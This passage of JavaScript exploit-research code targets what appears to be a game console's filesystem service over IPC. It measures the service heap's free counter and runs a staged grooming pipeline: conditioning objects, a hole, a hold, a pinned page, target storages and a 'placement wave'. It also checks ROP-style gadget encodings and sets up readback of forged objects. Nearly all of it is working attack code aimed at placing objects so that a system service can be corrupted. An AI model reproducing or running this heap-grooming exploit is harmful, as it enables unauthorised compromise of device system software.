 * costs that session and nothing else, and the reader session keeps answering the counter.
 */
    function openFreshDomain(packet) {
        const session = openFspSession();

        if (!session) {
            return {ok: false};
        }

        prepPacket(packet, 5, 8, [[16, 0x49434653], [24, 0], [32, 0]]);
        sendIPC(session, packet);

        const converted = cmifReply(packet);
        const root = converted.result === 0
            ? Number(read32(packet + BigInt(converted.data))) >>> 0 : 0;

        if (!root) {
            closeHandle(session);

            return {ok: false, result: converted.result};
        }

        return {ok: true, session, root};
    }

    async function probePersistFramings(readerSession, packet) {
        const source = allocPage(0x400);

        if (!source) {
            note("1p persist: no buffer");
            return;
        }

        writeStr(source, WAVE_DIR + "/persist");

        /*
         * The accepted shape is the header-only one, so the arguments live in the header. Each
         * variant changes one field and the result word is the oracle: a distinct error names the
         * field the service is unhappy about, and a nonzero object word names the shape that works.
         */
        const variants = [8, 0x10, 0x18, 0x20, 0x28].map((size) => ({
            name: "header-0x" + size.toString(16),
            send: (domain) => {
                prepPacket(packet, 4, size, [
                    [16, 1], [18, 0x10], [20, domain.root],
                    [32, CMIF_MAGIC], [40, PERSIST_CMD]
                ]);
                write16(packet + 0x12n, BigInt(size));

                return sendIPC(domain.session, packet);
            }
        }));


        for (const variant of variants) {
            const before = sampleFree(readerSession, packet);

            if (!before.ok) {
                note("1p persist " + variant.name + ": reader counter unavailable, stopping");
                return;
            }

            const domain = openFreshDomain(packet);

            if (!domain.ok) {
                note("1p persist " + variant.name + ": no domain (" + hex(domain.result || 0) + ")");
                continue;
            }

            const transport = Number(variant.send(domain)) >>> 0;
            const result = transport === 0 ? Number(cmifReply(packet).result) >>> 0 : null;
            const movedWord = transport === 0 ? Number(read32(packet + 0x10n)) >>> 0 : 0;
            const boxed = transport === 0 ? Number(read32(packet + BigInt(DOMAIN_BOX))) >>> 0 : 0;
            const boxedObject = transport === 0
                ? Number(read32(packet + BigInt(DOMAIN_OBJECT))) >>> 0 : 0;

            closeHandle(domain.session);

            const after = sampleFree(readerSession, packet);
            const delta = after.ok ? after.free - before.free : null;

            note("1p persist " + variant.name + ": transport=" + hex(transport) +
            " result=" + (result === null ? "?" : hex(result)) +
            " word=" + hex(movedWord) + " box=" + hex(boxed) +
            " object=" + hex(boxedObject) +
            " delta=" + (delta === null ? "?" : signedHex(delta)) +
            " reader=" + (after.ok ? "alive" : "dead"));
        }
    }

    /*
 * How much of a class-2 slab has to be freed before pages return. Opens one burst, closes all
 * of it, waits twice and reports the gain in pages. The partial list is used even when the
 * open fails, so a cap lower than the request still yields a measurement instead of nothing.
 */
    async function probeBurstStage(readerSession, packet, arena) {
        const start = sampleFree(readerSession, packet);
        const opened = openPageChildren(arena.session, arena.root, packet, BURST_STAGE_OBJECTS);

        note("2a burst: requested=" + BURST_STAGE_OBJECTS + " opened=" + opened.objects.length +
        (opened.ok ? "" : " (" + opened.detail + ")"));

        const afterOpen = sampleFree(readerSession, packet);

        note("2b burst cost: " + signedHex(start.ok && afterOpen.ok
            ? afterOpen.free - start.free : 0) +
        " pages=" + (start.ok && afterOpen.ok
            ? ((start.free - afterOpen.free) / 0x1000).toFixed(2) : "?"));

        let failures = 0;

        for (const objectId of opened.objects) {
            if (closeDomainObjectNow(arena.session, objectId, packet) !== 0) {
                failures++;
            }
        }

        const justClosed = sampleFree(readerSession, packet);

        await waitMs(RELEASE_SETTLE_MS);

        const afterWait = sampleFree(readerSession, packet);

        await waitMs(RELEASE_CONTROL_MS);

        const afterControl = sampleFree(readerSession, packet);

        note("2c burst release: objects=" + opened.objects.length + " failures=" + failures +
        " immediately=" + signedHex(afterOpen.ok && justClosed.ok
            ? justClosed.free - afterOpen.free : 0) +
        " after-wait=" + signedHex(afterOpen.ok && afterWait.ok
            ? afterWait.free - afterOpen.free : 0) +
        " control=" + signedHex(afterWait.ok && afterControl.ok
            ? afterControl.free - afterWait.free : 0) +
        " free=" + hex(afterControl.ok ? afterControl.free : 0) +
        " entry=" + hex(start.ok ? start.free : 0));
    }

    /*
 * The release, isolated at the scale the wave uses it. One burst opens two pages, the object
 * at the permanent index pins the first, everything else is retired so the second page goes
 * back, and the pin's page is then filled to exactly 128 slots. Releasing those 128 objects is
 * the wave's release step and nothing more -- no commit to hold the save mutex, no path copy,
 * no overflow, no write anywhere. The two waits bracket the release so a rise caused by the
 * game's own file system traffic shows up as clearly as one caused by closing the block.
 */
    async function probeReleaseStage(readerSession, packet, arena) {
        const start = sampleFree(readerSession, packet);

        note("1a stage start: free=" + hex(start.ok ? start.free : 0));

        const burst = openBurst(arena, packet, PAGE_OBJECTS * 2);

        if (!burst.ok) {
            note("1b stage burst failed: " + burst.detail);
            return;
        }

        const permanent = burst.objects[ORDER.synchronizerPermanent];
        let retired = 0;

        for (let index = 0; index < burst.objects.length; index++) {
            if (index === ORDER.synchronizerPermanent) {
                continue;
            }

            if (closeDomainObjectNow(arena.session, burst.objects[index], packet) === 0) {
                retired++;
            }
        }

        const afterRetire = sampleFree(readerSession, packet);

        note("1b stage retire: opened=" + burst.objects.length + " retired=" + retired +
        " permanent=" + hex(permanent) +
        " free=" + hex(afterRetire.ok ? afterRetire.free : 0));

        /* Quiesce before filling, so the fill's delta is not mixed with the retire's. */
        await waitMs(RELEASE_SETTLE_MS);

        const beforeFill = sampleFree(readerSession, packet);
        const children = openPageChildren(arena.session, arena.root, packet,
                                          ORDER.synchronizerFill);

        if (!children.ok) {
            note("1c stage fill failed: " + children.detail);
            return;
        }

        const filled = sampleFree(readerSession, packet);
        const fillCost = beforeFill.ok && filled.ok ? beforeFill.free - filled.free : null;

        note("1c stage fill: children=" + children.objects.length +
        " cost=" + (fillCost === null ? "?" : hex(fillCost)) +
        " expected=" + hex(ORDER.synchronizerFill * 0x20) +
        " free=" + hex(filled.ok ? filled.free : 0));

        const block = children.objects.concat([permanent]);
        let failures = 0;

        for (const objectId of block) {
            if (closeDomainObjectNow(arena.session, objectId, packet) !== 0) {
                failures++;
            }
        }

        const justClosed = sampleFree(readerSession, packet);

        await waitMs(RELEASE_SETTLE_MS);

        const afterWait = sampleFree(readerSession, packet);

        await waitMs(RELEASE_CONTROL_MS);

        const afterControl = sampleFree(readerSession, packet);
        const joined = waitedJoin(afterWait, afterControl);

        note("1d stage release: objects=" + block.length + " failures=" + failures +
        " immediately=" + (filled.ok && justClosed.ok
            ? signedHex(justClosed.free - filled.free) : "?") +
        " after-wait=" + joined.release +
        " control=" + joined.control +
        " free=" + hex(afterControl.ok ? afterControl.free : 0));
    }

    function waitedJoin(afterWait, afterControl) {
        const first = afterWait.ok && afterWait.free ? afterWait.free : 0;
        const second = afterControl.ok && afterControl.free ? afterControl.free : 0;

        return {release: first - second, control: second - first};
    }

    /*
 * Whether a close credits the counter, measured with nothing else in flight. Every release
 * number the wave reports is entangled with a fill, a permanent from another burst, the
 * commit and the readback staging blocks, so none of them can answer this. One object first:
 * if closing it refunds 0x20 the release is synchronous and the wave's zero is our own doing.
 * If it refunds nothing, the counter only tracks pages and every dose needs re-reading.
 */
    async function probeRelease(readerSession, packet, arena) {
        const quiet1 = sampleFree(readerSession, packet);
        const quiet2 = sampleFree(readerSession, packet);

        note("1a quiet: first=" + hex(quiet1.ok ? quiet1.free : 0) +
        " second=" + hex(quiet2.ok ? quiet2.free : 0) +
        " drift=" + signedHex(quiet1.ok && quiet2.ok ? quiet2.free - quiet1.free : 0));

        const one = openBurst(arena, packet, 1);
        const afterOne = sampleFree(readerSession, packet);
        const oneCost = one.ok && quiet2.ok && afterOne.ok ? quiet2.free - afterOne.free : null;

        note("1b single open: objects=" + (one.ok ? one.objects.length : 0) +
        " cost=" + (oneCost === null ? "?" : hex(oneCost)));

        const oneClosed = one.ok ? closeChildren(arena.session, one.objects, packet) : -1;
        const afterOneClose = sampleFree(readerSession, packet);
        const oneRefund = afterOne.ok && afterOneClose.ok ? afterOneClose.free - afterOne.free : null;

        note("1c single close: failures=" + oneClosed +
        " refund=" + (oneRefund === null ? "?" : signedHex(oneRefund)));

        const many = openBurst(arena, packet, PAGE_OBJECTS);
        const afterMany = sampleFree(readerSession, packet);
        const manyCost = afterOneClose.ok && afterMany.ok
            ? afterOneClose.free - afterMany.free : null;

        note("1d page open: objects=" + (many.ok ? many.objects.length : 0) +
        " cost=" + (manyCost === null ? "?" : hex(manyCost)) +
        " expected=" + hex(PAGE_OBJECTS * 0x20));

        const manyClosed = many.ok ? closeChildren(arena.session, many.objects, packet) : -1;
        const afterManyClose = sampleFree(readerSession, packet);
        const manyRefund = afterMany.ok && afterManyClose.ok
            ? afterManyClose.free - afterMany.free : null;

        note("1e page close: failures=" + manyClosed +
        " refund=" + (manyRefund === null ? "?" : signedHex(manyRefund)) +
        " expected=" + hex(PAGE_OBJECTS * 0x20));

        await waitMs(SETTLE_MS);

        const settled = sampleFree(readerSession, packet);

        note("1f settled: free=" + hex(settled.ok ? settled.free : 0) +
        " since-page-close=" + signedHex(afterManyClose.ok && settled.ok
            ? settled.free - afterManyClose.free : 0));
    }

    /*
     * The plan, computed from the entry reading. It is logged before anything allocates, so a
     * run that goes wrong still shows which volumes the heap asked for.
     */
    const plan = planGroom(last.free);

    note("0 plan pages=" + plan.pagesFree + " slack=" + hex(plan.slack) +
        " align=" + plan.alignObjects + " span=" + plan.spanPages +
        " keep=" + plan.keepPages +
        " target=" + hex(TARGET_BYTES_ESTIMATE));

    /*
     * Armed here, before the shaping: the two session clones cost 0x1c0 each in the FS heap,
     * and paying for them between step 6 and the release would land inside the window the
     * wave is about to measure.
     */
    let wave = null;

    if (RUN_PLACEMENT_WAVE) {
        const armed = preparePlacementWave(readerSession);

        if (armed.ok) {
            wave = armed;
            note("wave armed: guards=" + armed.guards.length +
                " signal=" + hex(armed.signal) +
                " scheduling=" + armed.guards[0].worker.scheduling.priority + "," +
                armed.guards[1].worker.scheduling.priority + "," +
                armed.trigger.scheduling.priority + "/core" + armed.scheduling.core +
                " blocks=" + armed.dirtyWrites);
        } else {
            note("PIPELINE: placement wave unavailable (" + armed.stage +
                ": " + armed.detail + ")");
        }
    }

    /*
     * The 5e pricing loop is gone. It opened and closed eight objects of the target class, and
     * those eight are exactly the free chunks the ten targets kept reusing -- measured as
     * 0x1b20 ten times over, never a page among them. Pricing is measured in place now, on the
     * allocations themselves, so nothing has to be opened just to be thrown away.
     */

    /* 1. Conditioning: eight light objects, eight heavy ones, then one exchange. */
    /*
     * The lights are cmd 2 on the same root, measured at 0x1C48 against the reference's
     * 0x1DA0. They share the heavy objects' class, which is the point: this step consumes the
     * remainder of a partial class-51 span, and a class-2 burst cannot do that.
     */
    const light = [];

    for (let index = 0; index < ORDER.light; index++) {
        const opened = openDomainCommand(arena.session, arena.root, LIGHT_CMD, packet);

        if (!opened.ok) {
            note("PIPELINE: light " + index + " failed (result=" + hex(opened.result) + ")");
            break;
        }

        light.push(opened.object);
    }

    const heavy = [];

    for (let index = 0; index < ORDER.heavy; index++) {
        const storage = openContentStorage(readerSession);

        if (storage) {
            heavy.push(storage);
        }
    }

    if (light.length !== ORDER.light || heavy.length !== ORDER.heavy) {
        note("PIPELINE: conditioning failed (light=" + light.length +
            " heavy=" + heavy.length + ")");
        light.forEach(object => closeDomainObjectNow(arena.session, object, packet));
        heavy.forEach(handle => closeHandle(handle));
        return;
    }

    const conditioned = sampleFree(readerSession, packet);

    await step("1 conditioning", conditioned, "light=" + light.length +
        " heavy=" + heavy.length);
    last = conditioned;

    /* One exchange: a heavy slot becomes a light one, the fork's phase lever. */
    closeHandle(heavy.pop());

    const exchanged = sampleFree(readerSession, packet);

    await step("1b exchange", exchanged);
    last = exchanged;

    /* 2. Population: eight 0xD0 groups and eleven class-2 parking pages. */
    const groups = [];

    for (let index = 0; index < ORDER.groups; index++) {
        const group = openReservationGroup(readerSession, packet, ORDER.groupObjects);

        if (!group.ok) {
            note("PIPELINE: group " + index + " failed (" + group.error + ")");
            groups.forEach(item => closeReservationGroup(item, true, packet));
            light.forEach(object => closeDomainObjectNow(arena.session, object, packet));
            heavy.forEach(handle => closeHandle(handle));
            return;
        }

        groups.push(group);
    }

    const population = sampleFree(readerSession, packet);

    await step("2 groups", population, "groups=" + groups.length +
        " objects=" + groups.length * ORDER.groupObjects);
    last = population;

    const parking = [];

    for (let index = 0; index < ORDER.parkingPages; index++) {
        const page = openBurst(arena, packet, PAGE_OBJECTS);

        if (!page.ok) {
            note("PIPELINE: parking page " + index + " failed (" + page.detail + ")");
            parking.forEach(item => releaseBurst(item, packet));
            groups.forEach(item => closeReservationGroup(item, true, packet));
            light.forEach(object => closeDomainObjectNow(arena.session, object, packet));
            heavy.forEach(handle => closeHandle(handle));
            return;
        }

        parking.push(page);
    }

    const parked = sampleFree(readerSession, packet);

    await step("2b parking", parked, "pages=" + parking.length);
    last = parked;

    /* 3. The hole: one uninterrupted burst, released at once, then a 33-object edge. */
    const hole = openBurst(arena, packet, ORDER.holePages * PAGE_OBJECTS + ORDER.holeTail);

    if (!hole.ok) {
        note("PIPELINE: hole burst failed (" + hole.detail + ")");
        return;
    }

    const holeHeld = sampleFree(readerSession, packet);

    await step("3 hole held", holeHeld, "objects=" + hole.objects.length);
    last = holeHeld;

    releaseBurst(hole, packet);

    const holeReleased = sampleFree(readerSession, packet);

    await step("3b hole released", holeReleased);
    last = holeReleased;

    const edge = openBurst(arena, packet, ORDER.holeTail);

    if (!edge.ok) {
        note("PIPELINE: hole edge failed (" + edge.detail + ")");
        return;
    }

    const edged = sampleFree(readerSession, packet);

    await step("3c hole edge", edged, "objects=" + edge.objects.length);
    last = edged;

    /*
     * 4. The hold. Everything above the pages we mean to keep is consumed and kept alive, so
     * that when the synchronizer asks for P there is exactly one free extent left and P is
     * carved at its base. Everything the span will need sits directly above P, and no medium
     * block exists anywhere else for the allocator to prefer: it is the only block there is.
     *
     * cmd 2 is the lever for this, not the class-2 burst. It costs 0x1B48 (1.7 pages) per
     * object and a session holds 499 of them, which is 851 pages -- the whole heap. The
     * class-2 burst caps at 14307 objects, 112 pages, so it can never do this job.
     */
    const beforeHold = sampleFree(readerSession, packet);
    /*
     * Only the span's own pages are kept. The commit does not need page cache here: its 1 MiB
     * of blocks is allocated when the file is created, in the ordinary phase, and the 56
     * in-wave writes only touch blocks that already exist -- they measured 0x7C0, not 256
     * pages. Keeping less is what lets the hold reach the cmd 2 cap, which is the saturation
     * the reference gets from its 35 heavy storages.
     */
    const keepPages = 1 + plan.spanPages + GROOM_TAIL_PAGES;
    const keepBytes = keepPages * EXPECTED_PAGE_BYTES;
    const holdBytes = beforeHold.ok ? Math.max(0, beforeHold.free - keepBytes) : 0;
    const bulkObjects = Math.min(Math.floor(holdBytes / BULK_OBJECT_BYTES), BULK_OBJECT_LIMIT);
    const remainBytes = holdBytes - bulkObjects * BULK_OBJECT_BYTES;
    const fineObjects = Math.max(0, Math.min(Math.floor(remainBytes / 0x20), PAGE_OBJECTS));

    note("4 plan: free=" + (beforeHold.ok ? hex(beforeHold.free) : "?") +
        " keep=" + keepPages + " pages hold=" + hex(holdBytes) +
        " bulk=" + bulkObjects + " fine=" + fineObjects);

    const hold = [];

    for (let index = 0; index < bulkObjects; index++) {
        const opened = openDomainCommand(arena.session, arena.root, LIGHT_CMD, packet);

        if (!opened.ok) {
            note("PIPELINE: hold " + index + " failed result=" + hex(opened.result));
            break;
        }

        hold.push({session: arena.session, object: opened.object});
    }

    const fine = fineObjects > 0 ? openBurst(arena, packet, fineObjects) : null;
    let held = sampleFree(readerSession, packet);

    /*
     * A floor, because the hold is the one step that can starve everything after it: below it
     * the reservation burst dies part way and the run is wasted. Better a line in the log than
     * a console that has to be power cycled.
     */
    if (held.ok && held.free < GROOM_FLOOR_BYTES) {
        note("FATAL: hold left " + hex(held.free) + " below the floor " +
            hex(GROOM_FLOOR_BYTES) + "; the groom would starve the wave.");

        return;
    }

    await step("4 hold", held, "bulk=" + hold.length + "/" + bulkObjects +
        " fine=" + (fine?.ok ? fine.objects.length : 0) + "/" + fineObjects +
        " keep=" + hex(keepBytes));
    last = held;

    /*
     * The conditioning storages stay open. Closing them is what hands the target class its
     * free chunks back: eight of them plus the four from the calibration are exactly the dozen
     * the ten targets happily reuse, measured as 0x1b20 every time. Kept alive, their chunks
     * are occupied, so the targets have to carve pages from the frontier -- which is the whole
     * condition for the span to sit where the aim expects it.
     */
    /*
     * 5. Page P. The synchronizer opens 255 objects, keeps the one at index 127 and retires
     * its neighbours, so the permanent object sits in the first fresh page whatever the
     * prior-hole phase was.
     */
    /*
     * P plus the span's pages, in one burst. The permanent keeps index 255 inside the first
     * page; everything else is retired, which leaves P full once the children arrive and the
     * span's pages free directly above it.
     */
    const synchronizerObjects = PAGE_OBJECTS * (1 + plan.spanPages);

    note("5 reservation burst: objects=" + synchronizerObjects +
        " pages=" + (1 + plan.spanPages) + " permanent=" + ORDER.synchronizerPermanent);

    const synchronizer = openBurst(arena, packet, synchronizerObjects);

    if (!synchronizer.ok) {
        note("PIPELINE: synchronizer failed (" + synchronizer.detail + ")");
        return;
    }

    const synchronizerHeld = sampleFree(readerSession, packet);

    await step("5 synchronizer held", synchronizerHeld,
               "objects=" + synchronizer.objects.length);
    last = synchronizerHeld;

    let retired = 0;

    for (let index = 0; index < synchronizer.objects.length; index++) {
        if (index === ORDER.synchronizerPermanent) {
            continue;
        }

        if (closeDomainObjectNow(synchronizer.session,
                                 synchronizer.objects[index], packet) === 0) {
            retired++;
        }
    }

    const pageP = sampleFree(readerSession, packet);

    await step("5b page P", pageP, "retired=" + retired + "/" +
        (synchronizerObjects - 1) +
        " permanent=" + hex(synchronizer.objects[ORDER.synchronizerPermanent]));
    last = pageP;

    /*
     * 5c. Fill the page. The permanent sits in the first fresh page with 127 free slots
     * around it; these children are what make the page full, so no later class-2 allocation
     * can split it. A fill that costs more than 127 chunks means the children carved another
     * page, which is the synchronizer missing its target.
     */
    /* One allocation first: it says whether the 127 free slots of the permanent's page are
     * still reachable, before the fill of 127 hides the answer inside a page charge. */
    const single = openBurst(arena, packet, 1);
    const singleRead = sampleFree(readerSession, packet);

    await step("5c0 single", singleRead, "cost=" +
        (pageP.ok && singleRead.ok ? hex(pageP.free - singleRead.free) : "?"));

    const children = openPageChildren(arena.session, arena.root, packet,
                                      ORDER.synchronizerFill);

    if (!children.ok) {
        note("PIPELINE: page fill failed (" + children.detail + ")");
        return;
    }

    const filled = sampleFree(readerSession, packet);
    const fillBytes = filled.ok && singleRead.ok ? singleRead.free - filled.free : null;
    const fillExpected = ORDER.synchronizerFill * 0x20;

    await step("5c page filled", filled, "children=" + children.objects.length +
        " expected=" + hex(fillExpected) +
        (fillBytes === null ? "" : fillBytes === fillExpected ? " exact" : " MISMATCH"));
    last = filled;

    /*
     * 6. The fork's releaseTargetParking: seven class-2 chunks go back right before the span
     * opens, no earlier. It is not about freeing memory, it is about the shape of the class-2
     * arena at the moment the span asks for room.
     */
    const gaveBack = [];

    for (let index = 0; index < TARGET_PARKING_RELEASE; index++) {
        const page = parking[parking.length - 1];

        if (!page || page.objects.length === 0) {
            break;
        }

        const object = page.objects.pop();

        if (closeDomainObjectNow(page.session, object, packet) === 0) {
            gaveBack.push(object);
        }
    }

    const unparked = sampleFree(readerSession, packet);

    await step("6a parking release", unparked, "chunks=" + gaveBack.length + "/" +
        TARGET_PARKING_RELEASE);
    last = unparked;

    /*
     * 6. Targets: the content storages that form the span above P. Nothing else is released
     * between the parking and this point: the span has to be carved from the frontier, and any
     * free span handed back first is a span it could take instead.
     */
    const targets = [];

    /*
     * The pair that once produced a page carve in the guards' dose: fill the old slab with six
     * file opens, then one more path request that has to carve. Measured then as 0x1d20 (page
     * plus four chunks plus a transient) and 0x16c0 (page plus one rename). Both runs fired and
     * both read `original`, but their header carried no alias at all, so that verdict said
     * nothing about the geometry. Now it does.
     */
    const slabFill = [];

    for (const path of wave ? wave.waveFillPaths : []) {
        if (ipcOpenFile(wave.commitHandle, path, 2)) {
            slabFill.push(path);
        }
    }

    const slabSource = allocPage(PATH_BYTES + 0x100);
    const slabSpawned = slabSource ? spawnPathSlab(packet, slabSource) : "no-buffer";
    const slabSample = sampleFree(readerSession, packet);

    note("6 slab: fill=" + slabFill.length + "/" + (wave ? wave.waveFillPaths.length : 0) +
        " spawn=" + slabSpawned +
        " free=" + hex(slabSample.ok ? slabSample.free : 0));

    for (let index = 0; index < ORDER.targets; index++) {
        const beforeTarget = sampleFree(readerSession, packet);
        const opened = openDomainCommand(arena.session, arena.root, HEAVY_CMD, packet);

        if (!opened.ok) {
            note("PIPELINE: target " + index + " failed result=" + hex(opened.result) +
                " transport=" + hex(opened.transport));
            break;
        }

        const afterTarget = sampleFree(readerSession, packet);
        const delta = beforeTarget.ok && afterTarget.ok
            ? beforeTarget.free - afterTarget.free : null;

        note("6 target " + index + ": delta=" + (delta === null ? "?" : signedHex(delta)) +
            " " + classifyTargetCost(delta, TARGET_BYTES_ESTIMATE));

        targets.push(opened.object);
    }

    const targeted = sampleFree(readerSession, packet);

    await step("6 targets", targeted, "storages=" + targets.length);
    last = targeted;

    /*
     * 6b. The fork's pin. One page of class-2 anchors has to cost exactly one page: cheaper
     * means the slab still had a page's worth of free slots, dearer means the burst carved
     * more than one page. Either way the reservation is not the single full page the aim
     * assumes, and this reading says so without needing a hit to prove it.
     */
    const pin = openBurst(arena, packet, PAGE_OBJECTS);
    const pinned = sampleFree(readerSession, packet);
    const pinBytes = targeted.ok && pinned.ok ? targeted.free - pinned.free : null;

    await step("6b pin", pinned, "anchors=" + (pin.ok ? pin.objects.length : 0) +
        " expected=" + hex(EXPECTED_PAGE_BYTES) +
        (pinBytes === null ? "" : pinBytes === EXPECTED_PAGE_BYTES ? " exact" : " MISMATCH"));

    last = pinned;

    /*
     * 5d and 7. The page's own proof and the wave. Closing the 128 chunks returns nothing by
     * itself, because the slab keeps its pages; the block comes back on the next allocation.
     * The wave does the release in band, lets the kick return the page, then starts the two
     * renames on the hole that leaves. The log line carries both readings.
     */
    const pageBlock = children.objects.slice();

    pageBlock.push(synchronizer.objects[ORDER.synchronizerPermanent]);

    /*
     * The targets join the readback set: they are the storages the forged way can land on, and
     * the arming candidate is only one of them.
     */
    if (wave) {
        wave.readbackHandles = [
            {kind: "session", handle: wave.candidate, label: "candidate"},
            ...targets.map((object, index) =>
                ({kind: "domain", session: arena.session, object, label: "target-" + index}))
        ];
    }

    if (RUN_RELEASE_IN_PIPELINE) {
        await releasePipelineStage(readerSession, packet, arena, {
            block: pageBlock, fine, parking
        });

        return;
    }

    const fired = await runPlacementWave({readerSession, packet, arena, block: pageBlock,
        prepared: wave, fine, parking});

    last = fired.last;

    note("PIPELINE summary: entry=" + hex(last.free) +
        " targets=" + targets.length + " permanent=" +
        hex(synchronizer.objects[ORDER.synchronizerPermanent]));

    /*
     * Every handle this pipeline opened is released here, newest first, so a second run
     * starts from the state the first one found.
     */
    hold.forEach(item => closeDomainObjectNow(item.session, item.object, packet));
    targets.forEach(object => closeDomainObjectNow(arena.session, object, packet));
    releaseBurst(fired.kick, packet);
    releaseBurst(pin, packet);
    releaseBurst(fine, packet);
    releaseBurst(single, packet);
    releaseBurst(edge, packet);
    releaseBurst(synchronizer, packet);
    parking.forEach(item => releaseBurst(item, packet));
    groups.forEach(item => closeReservationGroup(item, true, packet));
    light.forEach(object => closeDomainObjectNow(arena.session, object, packet));

    if (wave) {
        wave.guards.forEach(guard => closeHandle(guard.handle));
        closeHandle(wave.triggerHandle);
        closeHandle(wave.candidate);

        if (wave.commitHandle) {
            if (wave.dirtyFile) {
                closeHandle(wave.dirtyFile);
            }

            ipcDeleteDirectoryRecursively(wave.commitHandle, WAVE_DIR);
            ipcCommit(wave.commitHandle);
            closeHandle(wave.commitHandle);
        }
    }

    closeHandle(arena.session);
    await waitMs(SETTLE_MS);

    /*
     * Compared to a floor, not to the exact entry value: a few pages stay missing after every
     * run, the counter jitters by 0x50, and demanding equality made the log cry wolf while the
     * heap was in the state a next run can start from.
     */
    const recovered = await reconcileHeap(readerSession, packet,
                                          Math.max(ENTRY_FREE_MIN, sampleEntry - RECOVERY_SLACK));

    note("PIPELINE cleanup: free=" + hex(recovered.free) +
        " entry=" + hex(sampleEntry) +
        " recovered=" + (recovered.ok ? "yes/" + recovered.attempts : "no/" + recovered.attempts) +
        " curve=" + curveText(recovered) +
        " drift=" + (recovered.ok ? hex(recovered.free - sampleEntry) : "?"));
}

export async function run() {
    note("==============================");
    note("Placement probe: grooming and wave");
    note("==============================");
    note("Scope: class-2 objects and absent renames; no live path, commit, or copy trigger.");

    const tracker = beginAllocationTracking();

    if (!tracker) {
        note("FATAL: could not initialize allocation tracking.");
        return;
    }

    let readerSession = 0;

    try {
        readerSession = openFspSession();

        if (!readerSession) {
            note("FATAL: could not open the counter session.");
            return;
        }

        const packet = allocPage(PACKET_BYTES);

        if (!packet) {
            note("FATAL: could not allocate the packet buffer.");
            return;
        }

        note("setup: reader session and packet " + hex(packet));

        const broken = verifyGadgets();

        if (broken.length > 0) {
            note("FATAL: gadget encoding mismatch (" + broken.join(",") + ")");
            return;
        }

        note("gadgets: four encodings verified against the SDK");

        const entry = sampleFree(readerSession, packet);

        if (!entry.ok) {
            note("FATAL: entry cmd 1009 " + entry.stage + " (" + entry.detail + ")");
            return;
        }

        note("entry free=" + hex(entry.free) +
            " expected page charge=" + hex(EXPECTED_PAGE_BYTES));

        let baselineFree = entry.free;

        /*
         * Chaining runs is what this guard is for: the heap hands its pages back late, so a
         * probe started too soon measures a state no groom can be derived from.
         */
        if (entry.free < ENTRY_FREE_MIN) {
            const settled = await reconcileHeap(readerSession, packet, ENTRY_FREE_MIN);

            if (!settled.ok) {
                note("FATAL: entry heap not recovered, free=" + hex(settled.free) +
                    " below " + hex(ENTRY_FREE_MIN) + " after " + settled.attempts +
                    " attempts, curve=" + curveText(settled) + "; reboot the console.");
                return;
            }

            baselineFree = settled.free;
            note("entry heap recovered before the groom: free=" + hex(settled.free) +
                " after " + settled.attempts + " attempts, curve=" + curveText(settled));
        }

        if (RUN_TARGET_SATURATION) {
            await runTargetSaturation(readerSession, packet, baselineFree);
            return;
        }

        await runGroomingPipeline(readerSession, packet);
        await runConstructionOrder(readerSession, packet);

        if (!RUN_P2) {
            note("P2 phase skipped: the grooming pipeline is the default phase.");
            return;
        }

        const results = [];
        const modes = ["reuse", "reuse", "reuse"];

        /*
         * Every cycle runs, even after a failure. A first cycle that consumes pre-existing
         * holes and a second one that does not is the measurement this step exists for, and
         * stopping at the first miss would hide it.
         */
        for (let cycle = 1; cycle <= PAGE_CYCLES; cycle++) {
            const result = await runCycle(cycle, readerSession, packet,
                                          modes[cycle - 1] || "wrap");

            results.push({...result, mode: modes[cycle - 1] || "wrap"});
            note(result.message);
        }

        const completed = results.filter(item => item.ok);
        const clean = completed.filter(item => item.clean).length;
        const tolerated = completed.filter(item => item.tolerated).length;
        const charges = completed.map(item => hex(item.charge)).join(",") || "-";
        const restores = completed.map(item => hex(item.restore)).join(",") || "-";

        note("P2 summary: cycles=" + completed.length + "/" + PAGE_CYCLES +
            " charges=" + charges + " restores=" + restores +
            " clean=" + clean + " tolerated=" + tolerated);

        /*
         * The discriminating reading: a clean second cycle means the first one spent the
         * free holes and the allocator does return a whole page on a stable heap. No clean
         * cycle at all means the launch state never offers one, and the fork's grooming is
         * what has to build it.
         */
        /*
         * A reuse charge of zero means the reopened objects were served by the class
         * free list, so the page is available for placement even though the byte
         * counter never saw it come back.
         */
        const reused = completed.filter(item => item.mode === "reuse");
        const freeList = reused.filter(item => item.reuse === 0).length;
        let conclusion;

        if (reused.length > 0 && freeList === reused.length) {
            conclusion = "the chunks are reusable: the page is available for placement even though c5 never returns it";
        } else if (reused.length > 0 && freeList > 0) {
            conclusion = "reuse is partial: " + freeList + "/" + reused.length +
                " cycles got the chunks back for free";
        } else if (clean === PAGE_CYCLES) {
            conclusion = "every cycle exact: a whole page is filled and returned, no grooming needed";
        } else if (completed.length > 1 && completed[1].tolerated) {
            conclusion = "cycle 2 is clean: cycle 1 only spent pre-existing holes";
        } else if (tolerated > 0) {
            conclusion = "only transient-sized matches: the page closes within 0x70/0xB0 but never exactly";
        } else {
            conclusion = "no clean page in this launch state: grooming has to build it";
        }

        /*
         * Absolute drift between the first read and the last one. A stable heap keeps the
         * same value across cycles; a leaked cycle shifts it by one page every time, which
         * the per-cycle deltas cannot show.
         */
        const final = sampleFree(readerSession, packet);

        if (final.ok) {
            note("P2 drift: entry=" + hex(entry.free) + " final=" + hex(final.free) +
                " total=" + hex(final.free - entry.free));
        }

        note("P2 conclusion: " + conclusion + ".");

        await runConstructionOrder(readerSession, packet);
    } finally {
        if (readerSession) {
            closeHandle(readerSession);
        }

        freeTrackedAllocations(tracker);
        endAllocationTracking(tracker);
        await log("Cleanup complete.");
    }
}
